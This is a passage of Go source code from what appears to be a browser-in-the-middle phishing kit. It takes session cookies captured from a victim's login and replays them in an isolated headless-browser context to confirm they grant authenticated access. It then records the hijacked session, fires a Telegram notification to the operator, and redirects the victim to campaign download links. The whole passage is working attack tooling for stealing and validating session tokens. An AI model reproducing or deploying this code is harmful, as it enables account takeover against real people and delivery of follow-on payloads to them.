			b.markDynamicVerified(st.U, "authenticated provider page: "+st.T)
			return
		}
	}
	b.verifyMu.Lock()
	busy, last, tries, best := b.verifyBusy, b.lastVerify, b.verifyTries, b.verifyBest
	b.verifyMu.Unlock()
	if busy || tries >= 60 || best == "verified" {
		return
	}
	wait := 30 * time.Second
	if highAuth {
		wait = 10 * time.Second
	}
	if !last.IsZero() && time.Since(last) < wait {
		return
	}
	go b.triggerDynamicVerify(st.U)
}

func (b *BitmSession) triggerDynamicVerify(targetURL string) {
	b.verifyMu.Lock()
	if b.verifyBusy {
		b.verifyMu.Unlock()
		return
	}
	b.verifyBusy = true
	b.lastVerify = time.Now()
	b.verifyTries++
	b.verifyMu.Unlock()
	defer func() {
		b.verifyMu.Lock()
		b.verifyBusy = false
		b.verifyMu.Unlock()
	}()
	cookies, err := b.dynamicCookieJar(targetURL)
	if err != nil || len(cookies) == 0 {
		return
	}
	status, reason, finalURL := b.verifyDynamicCookies(cookies, targetURL)
	log.Debug("bitm dynamic verify: status=%s reason=%s url=%s", status, reason, bitmRedactURL(finalURL))
	if status == "verified" {
		b.markDynamicVerified(finalURL, reason)
	} else if status == "needs_review" {
		b.markDynamicReview(finalURL, reason)
	}
}

func (b *BitmSession) setDynamicStatus(status, finalURL, note string) {
	b.verifyMu.Lock()
	b.verifyBest = status
	b.verifyMu.Unlock()
	p := b.mgr.p
	if s := p.sessions[b.sid]; s != nil {
		s.SetCustom("verification_status", status)
		s.SetCustom("verification_url", finalURL)
		s.SetCustom("verification_note", note)
		if status == "verified" {
			s.SetCustom("verified_at", fmt.Sprintf("%d", time.Now().Unix()))
		}
	}
	_ = p.db.SetSessionCustom(b.sid, "verification_status", status)
	_ = p.db.SetSessionCustom(b.sid, "verification_url", finalURL)
	_ = p.db.SetSessionCustom(b.sid, "verification_note", note)
	if status == "verified" {
		_ = p.db.SetSessionCustom(b.sid, "verified_at", fmt.Sprintf("%d", time.Now().Unix()))
	}
}

func (b *BitmSession) markDynamicReview(finalURL, note string) {
	b.verifyMu.Lock()
	already := b.verifyBest == "verified"
	b.verifyMu.Unlock()
	if already {
		return
	}
	b.setDynamicStatus("needs_review", finalURL, note)
	b.mgr.recordBitmLinkFor(b)
}

func (b *BitmSession) markDynamicVerified(finalURL, note string) {
	b.verifyMu.Lock()
	if b.verifyBest == "verified" {
		b.verifyMu.Unlock()
		return
	}
	b.verifyMu.Unlock()
	b.snapMu.Lock()
	if b.frozen {
		b.snapMu.Unlock()
		return
	}
	b.frozen = true
	b.snapMu.Unlock()
	b.setDynamicStatus("verified", finalURL, note)
	p := b.mgr.p
	if s := p.sessions[b.sid]; s != nil {
		s.Finish(true)
		s.SetCustom("verification_status", "verified")
	}
	p.promoteStage(b.sid, database.StageAuthenticated)
	_ = p.db.SetSessionStage(b.sid, database.StageAuthenticated)
	log.Success("bitm dynamic verified: %s (%s)", b.providerHost, b.dynamicEmail)
	b.mgr.recordBitmLinkFor(b)
	go p.sendTelegramNotificationForSession(b.sid)
	doneURL := b.providerURL
	campSlug, campTok := b.campaignSlug, b.campaignToken
	if (campSlug == "" || campTok == "") && p.sessions[b.sid] != nil {
		if campSlug == "" {
			campSlug = p.sessions[b.sid].Custom["campaign"]
		}
		if campTok == "" {
			campTok = p.sessions[b.sid].Custom["campaign_token"]
		}
	}
	if cp := p.cfg.GetCampaign(campSlug); cp != nil && campaignHasDownload(p.cfg, cp) && campTok != "" {
		if ready, _ := p.campaignDownloadLinks(cp, campTok); ready != "" {
			doneURL = ready
		}
	}
	b.broadcast(map[string]any{"t": "done", "u": doneURL})
}

func dynamicCookieParam(c bitmDynamicCookie) map[string]any {
	p := map[string]any{"name": c.Name, "value": c.Value, "secure": c.Secure, "httpOnly": c.HTTPOnly}
	path := c.Path
	if path == "" {
		path = "/"
	}
	p["path"] = path
	if c.Expires > 0 {
		p["expires"] = c.Expires
	}
	if c.SameSite != "" {
		ss := strings.ToLower(c.SameSite)
		if ss == "lax" || ss == "strict" || ss == "none" {
			p["sameSite"] = c.SameSite
		}
	}
	host := strings.TrimPrefix(strings.ToLower(c.Domain), ".")
	if strings.HasPrefix(c.Name, "__Host-") || !strings.HasPrefix(c.Domain, ".") {
		p["url"] = "https://" + host + "/"
	} else {
		p["domain"] = strings.ToLower(c.Domain)
	}
	return p
}

func (b *BitmSession) verifyDynamicCookies(cookies []bitmDynamicCookie, targetURL string) (status, reason, finalURL string) {
	if b.frameConn() == nil || b.session() == "" {
		return "needs_review", "browser session not ready", ""
	}
	raw, err := b.requestBrowser("Target.createBrowserContext", map[string]any{"disposeOnDetach": true}, 8*time.Second)
	if err != nil || len(raw) == 0 {
		return "needs_review", "verification context unavailable", ""
	}
	var bc struct {
		BrowserContextID string `json:"browserContextId"`
	}
	if json.Unmarshal(raw, &bc) != nil || bc.BrowserContextID == "" {
		return "needs_review", "verification context unavailable", ""
	}
	defer b.requestBrowser("Target.disposeBrowserContext", map[string]any{"browserContextId": bc.BrowserContextID}, 5*time.Second)

	raw, err = b.requestBrowser("Target.createTarget", map[string]any{"url": "about:blank", "browserContextId": bc.BrowserContextID}, 8*time.Second)
	if err != nil || len(raw) == 0 {
		return "needs_review", "verification tab unavailable", ""
	}
	var ct struct {
		TargetID string `json:"targetId"`
	}
	if json.Unmarshal(raw, &ct) != nil || ct.TargetID == "" {
		return "needs_review", "verification tab unavailable", ""
	}
	raw, err = b.requestBrowser("Target.attachToTarget", map[string]any{"targetId": ct.TargetID, "flatten": true}, 8*time.Second)
	if err != nil || len(raw) == 0 {
		return "needs_review", "verification attach failed", ""
	}
	var at struct {
		SessionID string `json:"sessionId"`
	}
	if json.Unmarshal(raw, &at) != nil || at.SessionID == "" {
		return "needs_review", "verification attach failed", ""
	}
	_, _ = b.requestOnSession(at.SessionID, "Page.enable", nil, 4*time.Second)
	_, _ = b.requestOnSession(at.SessionID, "Network.enable", nil, 4*time.Second)
	for _, c := range cookies {
		_, _ = b.requestOnSession(at.SessionID, "Network.setCookies", map[string]any{"cookies": []map[string]any{dynamicCookieParam(c)}}, 4*time.Second)
	}
	if b.providerHost != "" {
		// Ask for desktop layout; the remote browser already has the victim's
		// viewport, this context uses the same dimensions by default.
	}
	if _, err := b.requestOnSession(at.SessionID, "Page.navigate", map[string]any{"url": targetURL}, 10*time.Second); err != nil {
		return "failed", "verification navigation failed", ""
	}
	deadline := time.Now().Add(12 * time.Second)
	var last dynamicPageState
	var lastU string
	stable := 0
	for time.Now().Before(deadline) {
		select {
		case <-b.done:
			return "failed", "session closed", ""
		case <-time.After(500 * time.Millisecond):
		}
		raw, err := b.requestOnSession(at.SessionID, "Runtime.evaluate", map[string]any{"expression": bitmDynamicStateJS, "returnByValue": true}, 4*time.Second)
		if err != nil || len(raw) == 0 {
			continue
		}
		var ev struct {
			Result struct {
				Value string `json:"value"`
			} `json:"result"`
		}
		if json.Unmarshal(raw, &ev) != nil || ev.Result.Value == "" {
			continue
		}
		var s dynamicPageState
		if json.Unmarshal([]byte(ev.Result.Value), &s) != nil {
			continue
		}
		if s.U == "" || s.U == "about:blank" || s.Ready != "complete" {
			continue
		}
		if s.U != lastU {
			lastU = s.U
			stable = 0
		} else {
			stable++
		}
		last = s
		if stable >= 2 {
			break
		}
	}
	if last.U == "" || last.U == "about:blank" {
		return "failed", "verification page did not load", ""
	}
	status, reason = classifyDynamicVerification(last)
	return status, reason, last.U
}
